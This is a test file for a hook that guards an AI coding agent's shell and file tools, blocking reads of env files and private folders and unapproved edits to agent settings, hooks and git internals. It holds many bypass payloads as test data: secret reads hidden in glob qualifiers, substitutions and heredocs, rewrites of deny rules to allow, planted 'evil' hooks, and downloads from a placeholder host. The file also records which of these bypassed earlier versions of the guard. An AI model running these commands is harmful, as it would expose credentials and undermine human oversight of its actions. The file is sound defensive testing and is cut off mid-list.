#!/usr/bin/env python3
"""protected_paths.py end to end: real payloads through the staged hook, HOME pointed at a
throwaway folder so the station's own private list is never read.
Target: the repo's hooks/protected_paths.py, staged as a station holds it (tests/hook_stage.py).
Run: python3 tests/station-hooks/test-protected-paths.py

deny and ask come back as a PreToolUse decision on stdout; a pass prints nothing; a guard that
cannot read its rules exits 2 (fail closed)."""
from __future__ import annotations

import json
import os
import shutil
import subprocess
import sys
import tempfile
import time
import unittest
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path
from unittest import mock

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
from hook_stage import hook  # noqa: E402

HOOK = hook("protected_paths.py")
DOT_ENV = "." + "env"          # joined, so this file's own text names no env file
BOM = chr(0xFEFF)


class Base(unittest.TestCase):
    """The staged hook and a throwaway home; the test classes below share it and inherit no tests."""

    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.home = Path(tmp.name)
        (self.home / ".claude" / "private").mkdir(parents=True)
        self.env = {**os.environ, "HOME": str(self.home), "XDG_STATE_HOME": str(self.home / "state")}
        for k in ("AGENTS_APP_SEAT", "BRAIN_SEAT"):
            self.env.pop(k, None)

    def run_hook(self, tool: str, ti: dict, cwd: str = "/repo", hook: Path = HOOK, extra: dict | None = None,
                 **env) -> tuple[str, str]:
        payload = json.dumps({"tool_name": tool, "tool_input": ti, "cwd": cwd, "hook_event_name": "PreToolUse",
                              **(extra or {})})
        r = subprocess.run([sys.executable, str(hook)], input=payload, capture_output=True, text=True,
                           env={**self.env, **env}, timeout=30)
        if r.returncode == 2:
            return "block", r.stderr
        self.assertEqual(r.returncode, 0, r.stderr)
        if not r.stdout.strip():
            return "pass", ""
        if tool == "run_command":
            out = json.loads(r.stdout)
            return out["decision"], out["reason"]
        out = json.loads(r.stdout)["hookSpecificOutput"]
        return out["permissionDecision"], out["permissionDecisionReason"]

    def bash(self, command: str, **kw) -> str:
        return self.run_hook("Bash", {"command": command}, **kw)[0]

    def staged_copy(self) -> Path:
        """A private copy of the staged hooks folder, for a test that changes a file beside the hook."""
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        return Path(shutil.copytree(HOOK.parent, Path(tmp.name) / "hooks"))

    def assert_all(self, commands, expected: str):
        """Each command through the hook, in parallel (each run is its own process), and every one
        whose verdict is not `expected` named in one failure."""
        commands = list(commands)
        with ThreadPoolExecutor(8) as pool:
            got = list(pool.map(self.bash, commands))
        wanted = expected if isinstance(expected, tuple) else (expected,)
        self.assertEqual([(c, g) for c, g in zip(commands, got) if g not in wanted], [], f"expected {expected}")


class Guard(Base):
    def test_literal_search_pattern_keeps_its_quote_context(self):
        # Shell text only. The hook receives these as data and never runs them.
        pattern = "^`?(system|.*(reply|prompt)).*(tools|after).*"
        self.assert_all((
            f"git diff --check; rg -n '{pattern}' tests/test_prompt.py | head",
            f"grep -E -e '{pattern}' notes.md",
            f"rg --regexp '{pattern}' src",
            "rg '^(name|.*)$(draft)' notes.md",
        ), "pass")
        subst = f"`cat<{DOT_ENV}`"
        self.assert_all((
            f"rg '{pattern}' {DOT_ENV}",
            f"rg -e '{pattern}' -f {DOT_ENV} notes.md",
            f"rg '{pattern}' .*",
            f"rg '{pattern}' notes.md; cat {DOT_ENV}",
            f"rg '{subst}' notes.md; grep {subst} notes.md",
            f'rg -e "{subst}" notes.md',
            f"rg 'prefix'{subst} notes.md",
            f"grep '{pattern}' <{DOT_ENV}",
        ), "deny")

    def test_search_literals_do_not_hide_outer_expansion(self):
        # Only test payloads, never shell input. The outer shell can expand
        # substitutions even if the inner text looks single-quoted.
        tick = f"`cat<{DOT_ENV}`"
        cmd = f"$(cat {DOT_ENV})"
        self.assert_all((f"rg '{tick}' notes.md", f"rg '{cmd}' notes.md"), "pass")
        self.assert_all((
            f"""bash -c "rg '{cmd}' notes.md" """,
            f"""bash -c "rg '{tick}' notes.md" """,
            f"cat <<END\nrg '{tick}' notes.md\nEND",
            f"bash <<END\nrg '{tick}' notes.md\nEND",
            f"""rg x "$(echo " -e '{tick}' ")" """,
            rf"""rg -n $'\'' ' -e '{tick}' '\' """,
        ), "deny")

    def test_literal_search_requires_unambiguous_shell_context(self):
        # Synthetic hook payloads only. No shell executes these strings.
        self.assert_all(("rg -n '^`?(.*)' notes.md 2>&1", "grep -E '^`?(.*)' docs &> out"), "pass")
        self.assert_all((
            'rg -c x notes.md & ruby -e \'system("cat ' + DOT_ENV + '; echo $(date)")\'; wait',
            "(true)#'\necho '; rg '`cat<" + DOT_ENV + "`' ' #'",
            'echo "${x:-" \' "}" \'; rg \'`cat<' + DOT_ENV + '`\' \' \\\'',
            'rg x =(ruby -e \'system("cat ' + DOT_ENV + '; echo $(date)")\' )',
            'rg -c x \\>& ruby -e \'system("cat ' + DOT_ENV + '; echo $(date)")\'; wait',
            'rg \'<<E\' notes.md\necho "\nE\nrg \'`cat<' + DOT_ENV + '`\' \'" \\\'',
            'false && echo "$[" \' "]" ; echo \'; rg \'`cat<' + DOT_ENV + '`\' \' \\\'',
            "ruby >&| rg -e 'puts `cat<" + DOT_ENV + "`'",
        ), "deny")

    def test_search_pattern_in_each_shell_payload(self):
        for command, expected in (("rg '^`?(.*)' notes.md", "pass"),
                                  (f"rg '^`?(.*)' {DOT_ENV}", "deny")):
            for extra in ({"prompt_id": "p"}, {"turn_id": "t"}):
                self.assertEqual(self.bash(command, extra=extra), expected)
            agy = {"hookEventName": "PreToolUse", "toolCall": {
                "name": "run_command", "args": {"CommandLine": command}}}
            self.assertEqual(self.run_hook("run_command", {}, extra=agy)[0], expected)

    def test_env_files_by_every_tool(self):
        for tool, ti in (("Read", {"file_path": f"/repo/{DOT_ENV}"}), ("Edit", {"file_path": f"/repo/{DOT_ENV}.local"}),
                         ("Write", {"file_path": f"/repo/{DOT_ENV}.production"}),
                         ("Grep", {"pattern": "KEY", "path": "config", "glob": f"{DOT_ENV}*"}),
                         ("Grep", {"pattern": "KEY", "path": "config", "glob": ".*"})):
            self.assertEqual(self.run_hook(tool, ti)[0], "deny", (tool, ti))
        for cmd in (f"cat {DOT_ENV}", f"cp config/{DOT_ENV}.local /tmp/x", f"grep -rl model ~/dev/*/{DOT_ENV}*",
                    f"cat {DOT_ENV}*", "cat .e*", "cat .???", "cat .*", "cat config/.*", "head -n 20 .*",
                    f"echo `cat {DOT_ENV}`", f"cat {{{DOT_ENV},}}", f"cat {DOT_ENV.upper()}", f"cat >{DOT_ENV}",
                    f"python3 -c \"print(open('{DOT_ENV}').read())\"", f"bash -c 'cat {DOT_ENV}'"):
            self.assertEqual(self.bash(cmd), "deny", cmd)

    def test_a_regex_after_a_shell_keyword_and_a_listing_are_not_reads(self):
        """Reported 2026-12-19: a grep pattern after `do` was read as a glob, and `du`/`ls` of a dotfile
        glob was refused though neither prints a file's contents. Both pass; every way to carry a
        listed name on into a read, and every bypass a security review found, stays refused."""
        regex = "grep -m1 -o 'version=[0-9a-z.\\-]*' $f"
        self.assert_all((f"for f in server*.log; do {regex}; done",
                         f"cd ~/.ollama/logs && for f in server*.log; do echo \"== $f\"; {regex}; done",
                         f"if true; then grep -o '[0-9a-z.]*' a.log; fi", f"while true; do grep -c '.*' a.log; done",
                         "du -sh ~/.claude-mem/.[!.]*", "du -sh .[!.]* | sort -rh | head", "ls -d .??*", "ls -la .*",
                         f"ls -la {DOT_ENV}", f"stat {DOT_ENV}", f"ls {DOT_ENV} 2>/dev/null; echo done"), "pass")
        self.assert_all((f"for f in x; do cat {DOT_ENV}; done", f"if true; then cat {DOT_ENV}; fi",
                         f"for f in server*.log; do grep -m1 KEY {DOT_ENV}; done",
                         f"ls {DOT_ENV} | xargs cat", f"ls {DOT_ENV}* | while read f; do cat $f; done",
                         f"cat $(ls {DOT_ENV}*)", f"cat `ls {DOT_ENV}`", f"ls {DOT_ENV}; cat {DOT_ENV}",
                         f"ls x && cat {DOT_ENV}", f"du --files0-from {DOT_ENV}", f"ls > {DOT_ENV}",
                         f"ls {DOT_ENV} | sh", "cat .*", "cat .e*", f"find . -name '.e*' -exec cat {{}} +",
                         f"grep -r --include='{DOT_ENV}*' KEY .", f"rg --hidden --no-ignore -g '{DOT_ENV}*' KEY",
                         "bash -c 'cd sub && cat .*'", "zsh -c \"cd sub; cat .e*\"", "cd a && cd b && cat .*",
                         "setopt globdots; cat *env", "ls ~/*/*/*/*/*/.e* | xargs cat",
                         # the listing exemption is an allowlist: a look-alike, a definition, an
                         # unlisted consumer or a saved listing keeps the name a read
                         f"ls() {{ cat \"$@\"; }}; ls {DOT_ENV}", f"function ls {{ cat $1; }}; ls {DOT_ENV}",
                         f"/tmp/ls {DOT_ENV}", f"./ls {DOT_ENV}", f"ls {DOT_ENV} | sed 's/^/cat /' | /bin/sh",
                         f"ls {DOT_ENV} | sed 's/^/cat /' | env sh", f"ls {DOT_ENV} | perl -ne 'open F, $_; print <F>'",
                         f"ls {DOT_ENV} | awk '{{getline l < $0; print l}}'", f"ls {DOT_ENV} > /tmp/n",
                         f"du -sX {DOT_ENV} .", f"ls {DOT_ENV} | sort -o{DOT_ENV}",
                         # zsh glob qualifiers that run code, in every spelling zsh accepts
                         f"ls {DOT_ENV}(e:'cat $REPLY':)", f"ls {DOT_ENV}(Ne:'cat $REPLY':)",
                         f"cat {DOT_ENV}(Ne:'cat $REPLY':)", f"ls {DOT_ENV}(.e:'cat $REPLY':)",
                         f"ls {DOT_ENV}(e{{'cat $REPLY'}})", "ls .*(e:'cat $REPLY':)", "ls .*(Ne:'cat $REPLY':)",
                         "ls .e*(Ne:'cat $REPLY':)", "ls .*(+show)", f"x=({DOT_ENV}(e:'cat $REPLY':)); print $x",
                         f"{{ls {DOT_ENV}(e:'cat $REPLY':)}}", f"(ls {DOT_ENV}(e:'cat $REPLY':))",
                         f"ls {DOT_ENV}(e:'cat $REPLY':N)", f"x=(); x+=({DOT_ENV}(e:'cat $REPLY':)); print $x",
                         f"ls {DOT_ENV}(e:'cat $REPLY':)>/dev/null", f"print {{{DOT_ENV}(e:'cat $REPLY':),y}}"), "deny")
        # a conventional-commit scope is prose, not a qualifier
        self.assert_all((f'git commit -m "fix(core): load {DOT_ENV} files"', f'git commit -m "fix(e2e): handle {DOT_ENV} files"',
                         f'git commit -m "docs(guide.md): mention {DOT_ENV}"', f'echo "chore(release): {DOT_ENV} notes" >> /tmp/n',
                         f'git commit -m "feat(cache): add {DOT_ENV}.example (e.g. keys)"', "grep -E '(e:|x+)' a.log"),
                        "pass")
        self.assertEqual(self.run_hook("Grep", {"pattern": "KEY", "glob": f"{DOT_ENV}*", "path": "."})[0], "deny")

    def test_a_mention_in_prose_and_the_safe_variants_pass(self):
        """The ruling: a file the command reads or writes, not a word in its text."""
        for cmd in (f'git commit -m "docs: mention {DOT_ENV} handling"', f"cat {DOT_ENV}.example",
                    "grep -rn process.env src/", "git status --short", f"ls {DOT_ENV}rc",
                    "grep -ln x hooks/* tests/*", "ls *.md",
                    "grep -E '.*' src/app.py", "python3 -c \"import re; re.search('.*?', 'abc')\""):
            self.assertEqual(self.bash(cmd), "pass", cmd)
        for name in (f"{DOT_ENV}.example", f"{DOT_ENV}.sample", f"{DOT_ENV}rc", ".environment.md"):
            self.assertEqual(self.run_hook("Read", {"file_path": f"/repo/{name}"})[0], "pass", name)
        self.assertEqual(self.run_hook("Agent", {"prompt": f"read {DOT_ENV}"})[0], "pass")

    def test_regex_in_a_heredoc_fed_to_a_program_and_a_redirect_elsewhere_are_not_hits(self):
        """Measured 2026-12-16: most refusals of the last 7 days were these two misreads."""
        self.assert_all((
            "python3 - <<'EOF'\nimport re\nprint(re.findall(r\"(.*?)x\", 'ax'))\nEOF",
            "cat > /tmp/probe.py <<'EOF'\nP = re.compile(r'[0-9.]*')\nQ = '.*'\nEOF",
            "python3 ~/.claude/hooks/procguard.py --timeout 9 -- python3 x.py > /tmp/run.log 2>&1",
            "python3 ~/.claude/skills/wrap-up/scripts/closeout_lint.py . > /tmp/lint.txt",
            "ls ~/.claude/hooks/station_check.py 2>&1 | tail -1",
            "cat ~/.claude/CLAUDE.md > /tmp/copy.md",          # a copy out of ~/.claude writes nothing into it
        ), "pass")
        self.assert_all((
            f"python3 - <<'EOF'\nprint(open('{DOT_ENV}').read())\nEOF",
            f"python3 - <<'EOF'\nimport glob\nprint(glob.glob('{DOT_ENV}*'))\nEOF",
            "bash <<'EOF'\ncat .*\nEOF",
            "sh -s <<'EOF'\nhead -n 3 .*\nEOF",
        ), "deny")
        self.assert_all((
            "cat <<'EOF' > ~/.claude/settings.json\n{}\nEOF",
            "python3 x.py > ~/.claude/hooks/y.py",
            "cp /tmp/a ~/.claude/hooks/x.py > /tmp/log",
            "echo x > \"$T/y\"; cat ~/.claude/settings.json",
            "cd ~/.claude && python3 ~/.claude/hooks/x.py > out.txt",
            # the second security review's probes (2026-12-16): writes a redirect used to give away
            "git clone https://example.invalid/x.git ~/.claude/skills/x > /tmp/clone.log 2>&1",
            "git -C ~/.claude pull > /tmp/pull.log 2>&1",
            "echo x > ~/\".claude/x\"", "echo x > ~/.cl\\aude/x", "env -C ~/.claude sh -c 'echo x > CLAUDE.md' > /tmp/o",
        ), ("ask", "deny"))
        self.assert_all((
            "python3 - <<'EOF'\nimport glob, os\nfor f in glob.glob(os.path.expanduser('~/.claude/state/*')): os.remove(f)\nEOF",
            "cat <<'EOF' | sudo sh\nrm -f ~/.claude/state/x\nEOF",
            "cat <<'EOF' | env bash\ncat .*\nEOF", "sudo -s <<'EOF'\ncat .*\nEOF", "tcsh <<'EOF'\ncat .*\nEOF",
            "ssh localhost <<'EOF'\ncat .*\nEOF", "echo '<<EOF'; cat .*", "cat <<E\"OF\"\nx\nEOF\ncat .*",
            "go build -o ~/.claude-mem/bin/node ./cmd > /tmp/build.log 2>&1",
        ), "deny")

    def test_pattern_text_of_sed_grep_and_find_is_not_a_glob_and_a_file_beside_it_still_is(self):
        """Measured 2026-12-17 over 14 days of real commands: 32 of the env-file rule's 68 refusals were
        a sed script, a grep or rg pattern after `;` or a newline, or a find pattern that names no
        file. Each shape is cut from one of those commands, with its names changed."""
        self.assert_all((
            "ls src | sed 's|.*/||' | sort",
            "ls reviews | sed -E 's/[0-9a-f]{6,}.*//' | sort | uniq -c",
            "grep -o 'parser(\"[a-z]*\"' cli.py | sed 's/.*(\"//' | sort",
            "sed 's/=.*/=VALUE/' config.toml",
            "sed -i '' 's/-[a-z].*//' notes.txt",
            "ls src | sed -ne 's|.*/||p'",
            "cd src; rg -n \"run:.*(test|vitest)|name:.*[Tt]est\" workflows/",
            "cd src; grep -n -iE '\\.config/.*(public|publish)' notes.md",
            "echo \"--- dates\"; grep -n -E \"prep_date|getByText\\(.*(20|May|Dec)\" page.test.tsx",
            "cd src\ngrep -n \"open(.*\\\"w\\|argparse\" lint.py",
            "wc -l a.md | head -8; grep -rh -o -i 'example\\.org/abs/[0-9.]*' . 2>/dev/null | sort -u",
            "find . -maxdepth 1 -not -name '.*' | sort",
            "find . -path '*/.git' -prune -o -path './.*' -prune -o -type l -print",
            "find \"$d\" -mindepth 1 -type d ! -name '.*' | wc -l",
        ), "pass")
        self.assert_all((
            f"sed -n p {DOT_ENV}", "sed 's/x/y/' .*", f"sed -e 's/x/y/' {DOT_ENV}", f"sed -i '' 's/a/b/' config/{DOT_ENV}",
            f"sed -f script.sed {DOT_ENV}",
            f"cd src; grep -n KEY {DOT_ENV}", f"cd src; cat {DOT_ENV}", "cd src; grep -c x .*", f"cat a\ncat {DOT_ENV}",
            f"cat a;cat {DOT_ENV}", f"echo \"a;\" ; cat {DOT_ENV}",
            # a pattern file is not the pattern: the file after it is still read
            f"grep -f pats.txt {DOT_ENV}", f"grep --file=pats.txt {DOT_ENV}", f"grep --file pats.txt {DOT_ENV}",
            f"find . -name '{DOT_ENV}*'", "find . -name '.e*'", f"find . -name '.*' -o -name x; cat {DOT_ENV}",
            # a quoted `;` is no separator, so the word after it is still cat's file, never rg's pattern
            f"cat \"a;\" rg {DOT_ENV}",
        ), "deny")

    def test_no_file_is_skipped_as_a_pattern_it_is_not(self):
        """The security review's probes of the pattern-text change (2026-12-17): each of these reads
        or writes the file, and a first version of the change let every one through."""
        self.assert_all((
            # an empty pattern is the pattern, and prints the whole file
            f"grep '' {DOT_ENV}", f"grep -- '' {DOT_ENV}", f"rg '' {DOT_ENV}", f"sed '' {DOT_ENV}",
            "bash <<'EOF'\ngrep '' .*\nEOF",
            # after `--` the next word is the pattern, whatever it starts with
            f"grep -- -x {DOT_ENV}",
            # a script or pattern attached to its flag, or a flag cluster holding -e or -f: every operand is a file
            f"sed -nep {DOT_ENV}", f"sed -n -ep {DOT_ENV}", f"sed -nf {DOT_ENV}", f"grep -e. {DOT_ENV}",
            f"sed -ne p {DOT_ENV}", f"grep -ne x {DOT_ENV}", f"grep -fe {DOT_ENV}", f"grep x -ne y {DOT_ENV}",
            # the `|` of a `>|` redirect is no pipe, and one inside `${...}` is text
            f"cat >| sed {DOT_ENV}", f"cat >| grep {DOT_ENV}", f"cat ${{v:-x| sed {DOT_ENV}}}",
            # a command substitution in the pattern's place is run by the shell
            f"sed $(cat<{DOT_ENV}) x", f"grep $(cat<{DOT_ENV}) x", f"sed `cat<{DOT_ENV}` x",
            # vetting pass 2026-12-17 (G1-G3): -e/--regexp substitution, quoted substitution with whitespace, ANSI-C quoting
            f"grep -e $(cat<{DOT_ENV}) x", f"sed -e $(cat<{DOT_ENV}) x",
            f"grep --regexp $(cat<{DOT_ENV}) x", f"sed -ne $(cat<{DOT_ENV}) x",
            f'grep "$(cat {DOT_ENV})" x', f'sed "$(cat {DOT_ENV})" x', f'grep -e "$(cat {DOT_ENV})" x',
            f"cat $'\\';'' sed {DOT_ENV}", f"cat $'\\';'' grep {DOT_ENV}",
            # a find pattern names no file, but a find that acts on what it finds reads them
            "find . -name '.*' -exec cat {} +", "find . -regex '.*' -exec cat {} +",
            "find . -name '.*' -print0 | xargs -0 cat",
        ), "deny")
        self.assert_all((
            "sed -i '' ~/.claude/settings.json", "sed -i -es/a/b/ ~/.claude/settings.json",
        ), ("ask", "deny"))

    def test_the_file_after_every_form_of_pattern_is_read_wherever_the_command_sits(self):
        """Every command here reads the env file as a file, whatever comes before or after it on the
        line. Run in-process on the staged hook: a few thousand commands, one interpreter."""
        reads = [f"{verb} {args} {DOT_ENV}" for verb in ("grep", "rg") for args in (
            "x", "-n x", "-rn x", "-iE 'a.*b'", "-ne x", "-n -e x", "-e x", "-e x -e y", "--regexp x", "--regexp=x",
            "-- x", "-- -x", "-f pats", "--file=pats", "--file pats", "-nf pats", "-A 2 x", "-m 1 x", "x -r", "''", "-c ''")]
        reads += [f"sed {args} {DOT_ENV}" for args in (
            "p", "-n p", "-ne p", "-e p", "-n -e p -e q", "--expression=p", "--expression p", "-f s.sed", "-nf s.sed",
            "-E -n p", "''", "-i '' p", "-i.bak p", "-- p", "-n -- p", "-nep", "-n -ep")]
        reads += [f"cat {DOT_ENV}", f"find . -name '.*' -exec cat {{}} + ; cat {DOT_ENV}"]
        before = ("", "cd src; ", "cd src && ", "ls | ", "x=1; ", "echo \"a;b\" ; ", "true\n", "echo ${v:-a|b}; ",
                  "date >| out; ", "echo $((1|2)); ", "grep -c x notes.md; ", "sed -n p notes.md | ", "echo 'it;s' ; ")
        after = ("", " | head", "; echo done", " 2>&1", " >| out", "\necho done", " || true")
        sys.path.insert(0, str(HOOK.parent))
        self.addCleanup(sys.path.remove, str(HOOK.parent))
        import protected_paths
        with mock.patch.dict(os.environ, {"HOME": str(self.home)}):
            passed = [b + r + a for b in before for r in reads for a in after
                      if protected_paths.decide(protected_paths.Call(
                          {"tool_name": "Bash", "tool_input": {"command": b + r + a}, "cwd": "/repo"})) is None]
        self.assertEqual(passed, [])
        self.assertGreater(len(before) * len(reads) * len(after), 5000)

    def test_a_code_string_is_read_whatever_spells_its_flag(self):
        """A quoted string that a shell or an interpreter runs is command text: after a code flag alone
        or last in a cluster, attached to it, or handed to a program that runs it. Prose stays prose,
        and a shell in one command of a line does not make code of the next command's message."""
        f = f"/srv/app/{DOT_ENV}"
        self.assert_all((f"bash -lc 'cat {f} | head -1'", f"zsh -ic 'cat {f} | head -1'", f"sh -ec 'cat {f}; echo done'",
                         f"bash -c'cat {f} | head -1'", f"python3 -Ic \"print(open('{f}').read()); print(1)\"",
                         f"perl -ne 'BEGIN {{ open F, \"{f}\"; print <F> }}' /dev/null",
                         f"node -pe \"require('fs').readFileSync('{f}', 'utf8')\"",
                         f"watch 'cat {f} | head -1'", f"ssh host 'cat {f} | head -1'",
                         f"find /tmp -maxdepth 0 -exec sh -lc 'cat {f} | head -1' \\;",
                         f"echo start; sudo bash -lc 'cat {f} | head -1'"), "deny")
        self.assert_all((f"git commit -m 'refuse cat {DOT_ENV} in the guard'",
                         f"gh pr create --title 'guard: cat {DOT_ENV} stays refused' --body 'see the matrix'",
                         f"git log -1 --grep 'cat {DOT_ENV} stays refused' --oneline",
                         f"bash -lc 'echo one two'; git commit -m 'refuse cat {DOT_ENV} here'",
                         f"echo \"the {DOT_ENV} file is never committed\""), "pass")

    def test_private_and_state_folders(self):
        h = self.home
        for cmd in ("cat ~/.claude/private/terms.txt", "ls ~/.claude/private", "touch $HOME/.claude/state/memory-gate-ack"):
            self.assertEqual(self.bash(cmd), "deny", cmd)
        self.assertEqual(self.bash("cat private/terms.txt", cwd=str(h / ".claude")), "deny")     # relative, from inside
        self.assertEqual(self.run_hook("Read", {"file_path": str(h / ".claude/private/terms.txt")})[0], "deny")
        self.assertEqual(self.run_hook("Glob", {"path": str(h / ".claude"), "pattern": "private/*"})[0], "deny")
        self.assertEqual(self.run_hook("Read", {"file_path": str(h / ".claude/../.claude/state/x")})[0], "deny")

    def test_claude_mem_bin_takes_no_new_file_but_may_be_read_or_removed(self):
        for cmd in ("cp /tmp/x ~/.claude-mem/bin/git", 'mv ./git "$HOME/.claude-mem/bin/"', "chmod +x ~/.claude-mem/bin/git",
                    "curl -o ~/.claude-mem/bin/claude https://example.invalid/c", "echo x > ~/.claude-mem/bin/git"):
            self.assertEqual(self.bash(cmd), "deny", cmd)
        for cmd in ("ls -l ~/.claude-mem/bin", "cat ~/.claude-mem/bin/uvx", "rm ~/.claude-mem/bin/git",
                    "tail ~/.claude-mem/logs/x.log"):
            self.assertEqual(self.bash(cmd), "pass", cmd)
        self.assertEqual(self.bash("rm -rf ~/.claude-mem/bin"), "ask")      # no rule on the folder: a recursive delete like any other

    def test_the_installed_git_hooks_are_not_edited_by_hand(self):
        h = self.home
        for tool in ("Write", "Edit"):
            decision, reason = self.run_hook(tool, {"file_path": str(h / ".config/git/hooks/sanitize-gate")})
            self.assertEqual(decision, "deny", tool)
            self.assertIn("install-git-hooks.sh", reason)
        self.assertEqual(self.run_hook("Read", {"file_path": str(h / ".config/git/hooks/dispatch")})[0], "pass")

    def test_claude_config_and_repo_permission_files_ask_first(self):
        h = self.home
        decision, reason = self.run_hook("Edit", {"file_path": str(h / ".claude/settings.json")})
        self.assertEqual(decision, "ask")
        self.assertIn("global ~/.claude config folder", reason)
        self.assertEqual(self.run_hook("Write", {"file_path": "/work/repo/.claude/settings.local.json"})[0], "ask")
        self.assertEqual(self.run_hook("Read", {"file_path": str(h / ".claude/settings.json")})[0], "pass")
        self.assertEqual(self.run_hook("Write", {"file_path": "/work/repo/notes.md"})[0], "pass")
        decision, reason = self.run_hook("Edit", {"file_path": str(h / ".claude/settings.json")}, AGENTS_APP_SEAT="s1")
        self.assertEqual(decision, "deny")
        self.assertTrue(reason.startswith("brain-gate: claude-folder: seat s1"))

    def test_a_shell_write_to_claude_config_or_repo_permissions_asks_too(self):
        # With no blanket shell-write ban, these files need their own shell rule.
        (self.home / ".claude" / "rules").mkdir(parents=True)
        for f in ("CLAUDE.md", "rules/a.md"):   # real files, as on a station: a read of one must still pass
            (self.home / ".claude" / f).write_text("x\n")
        for cmd in ("echo x > ~/.claude/CLAUDE.md", "cp evil.md ~/.claude/agents/reviewer.md",
                    "echo x > ~/.claude/rules/tests.md", "echo '{}' > .claude/settings.local.json",
                    "tee /work/repo/.claude/settings.json < x", "echo x >> ~/.claude/CLAUDE.md",
                    "cmd 2> ~/.claude/rules/log.md", "echo x >& ~/.claude/CLAUDE.md", "echo x &> ~/.claude/CLAUDE.md",
                    "sed -i '' s/x/y/ ~/.claude/CLAUDE.md", "perl -pi -e s/x/y/ ~/.claude/rules/a.md",
                    "dd of=~/.claude/CLAUDE.md", "truncate -s0 ~/.claude/CLAUDE.md",
                    "python3 -c \"import shutil; shutil.copy('e', '~/.claude/CLAUDE.md')\"",
                    "sed -i s/a/b/ .claude/settings.local.json"):
            self.assertEqual(self.bash(cmd), "ask", cmd)
        for cmd in ("cat ~/.claude/CLAUDE.md", "ls ~/.claude/agents", "bash ~/.agents/sync-hooks.sh",
                    "grep -n allow .claude/settings.local.json", "rm ~/.claude/skills/old-link",
                    "cat ~/.claude/CLAUDE.md 2>/dev/null", "grep -q x ~/.claude/rules/a.md >/dev/null 2>&1",
                    "sed -n 1,5p ~/.claude/CLAUDE.md", "perl -ne print ~/.claude/rules/a.md"):
            self.assertEqual(self.bash(cmd), "pass", cmd)

    def test_every_other_write_into_claude_still_asks(self):
        """Only the script run is left out: every write form asks, including the third review's probes
        against a narrower reading of what a command writes (2026-12-15)."""
        S = "~/.claude/settings.json"
        self.assert_all((
            "cd ~/.claude && echo x > CLAUDE.md",
            "echo x >& ~/.claude/CLAUDE.md", "chmod +x ~/.claude/statusline.sh", "touch ~/.claude/rules/new.md",
            "python3 ~/.claude/x.py > ~/.claude/rules/out.md", "bash ~/.claude/x.sh 2> ~/.claude/x.sh",
            "python3 ~/.claude/hooks/procguard.py -- cp evil " + S,
            "python3 -c \"import shutil; shutil.move('e', '~/.claude/CLAUDE.md')\"",
            f"mv {S} /tmp/old", "mv .claude/settings.json /tmp/old", f"command cp evil {S}", f"sudo tee {S} < evil",
            f"if true; then cp evil {S}; fi", f"find . -name x -exec cp evil {S} \\;", f"xargs -I{{}} cp {{}} {S} < list",
            "(cd ~/.claude && cp evil settings.json)", f"sleep 1 & cp evil {S}", f"echo x >| {S}",
            f"exec 3<> {S}", f"exec 10> {S}", "echo x > \"$HOME\"/.claude/settings.json",
            "cp -t ~/.claude/hooks evil.py", "wget --output-document=$HOME/.claude/settings.json http://x",
            f"sed -Ei 's/deny/allow/' {S}",
            "cp /tmp/evil.py \\; ~/.claude/hooks/", "cp /tmp/s \\; $HOME/.claude/settings.json",
"cp /tmp/s \\& .claude/settings.local.json", f"tee \\; {S} < x",
            f"echo x &> {S}", f"echo x 2>&1 > {S}",
            "cp $'\\';a='\\' ~/.claude/hooks/", "cp $'\\';a='\\' .claude/settings.json",
            f"tee <<<$'\\';a='\\' {S}", "cp \"$(echo \"; a=\")\" ~/.claude/hooks/",
            "python3 -c \"open('$HOME/.claude/settings.json', \\\"w\\\").write('{}')\""), ("ask", "deny"))

    def test_a_shell_write_aimed_at_the_settings_hooks_or_git_internals_is_refused(self):
        """The target the command names is what counts (these cases came with the retired shell write guard)."""
        self.assert_all((
            "echo '{}' > ~/.claude/settings.json", "jq . x.json | tee ~/.claude/settings.local.json",
            "cp /tmp/h.py ~/.claude/hooks/new_hook.py", "sed -i '' 's/a/b/' $HOME/.claude/hooks/content_guard.py",
            "printf x >> .git/config", "ln -s ../../x .git/hooks/pre-commit", "mv /tmp/c ../other/.git/config",
            "dd if=/tmp/x of=.git/hooks/post-commit",
            "python3 -c \"open('/repo/.git/config','w').write('x')\"",
            "echo /tmp/x > ~/.config/git/hooks/sanitize-gate", "cp /tmp/d ~/.config/git/hooks/dispatch",
            "python3 - <<'EOF'\nopen('/repo/.git/config', 'w').write('x')\nEOF",
            "python3 - <<'EOF'\nfrom pathlib import Path\nPath('~/.claude/settings.json').expanduser().write_text('{}')\nEOF",
            "cat <<'EOF' > ~/.claude/settings.json\n{}\nEOF",
            "bash <<'EOF'\necho x > ~/.claude/settings.json\nEOF",
            "python3 - <<'EOF'\nfrom pathlib import Path\nPath('notes.md').write_text('x')\nEOF\ncp /tmp/h.py ~/.claude/hooks/x.py"), "deny")
        decision, reason = self.run_hook("Bash", {"command": "cp /tmp/h.py ~/.claude/hooks/x.py"})
        self.assertEqual(decision, "deny")
        self.assertIn("bash sync-hooks.sh", reason)
        self.assert_all((
            "echo x > notes.md", "sed -i '' 's/a/b/' README.md", "cp a.txt b.txt", "cat ~/.claude/settings.json > /tmp/s.json",
            "git config --local user.name t", "bash sync-hooks.sh", "ls ~/.claude/hooks", "cat .git/config",
            "git commit -m 'edit .git/config docs'", "echo x | tee /tmp/out.txt",
            "cat ~/.config/git/hooks/sanitize-gate", "sh skills/sanitize/git-hooks/install-git-hooks.sh --check"), "pass")

    def test_running_a_tool_from_the_config_folder_is_not_a_write_of_it(self):
        """Seen 2026-12-18 in a replay of 14 days: the ask fired on commands that only ran a script
        from ~/.claude while writing somewhere else."""
        self.assert_all((
            "cd /repo && python3 ~/.claude/skills/build/scripts/slices.py close kg --review /tmp/r.json | tee /tmp/out.txt",
            "python3 ~/.claude/hooks/procguard.py --timeout 900 -- sh -c 'python3 tests/run_all.py > out.log'",
            "python3 ~/.claude/skills/spec/scripts/spec_check.py tasks/SPEC-X.md; touch tasks/done.txt"), "pass")
        # the same script named again as a target, or a second config path beside it, still asks
        self.assert_all((
            "python3 ~/.claude/x.py > ~/.claude/rules/out.md", "bash ~/.claude/x.sh 2> ~/.claude/x.sh",
            "python3 ~/.claude/skills/x/run.py && cp evil.md ~/.claude/CLAUDE.md",
            "FOO=1 ~/.claude/skills/x/run.sh --flag && cp a.txt b.txt",     # a path as the command word stays in
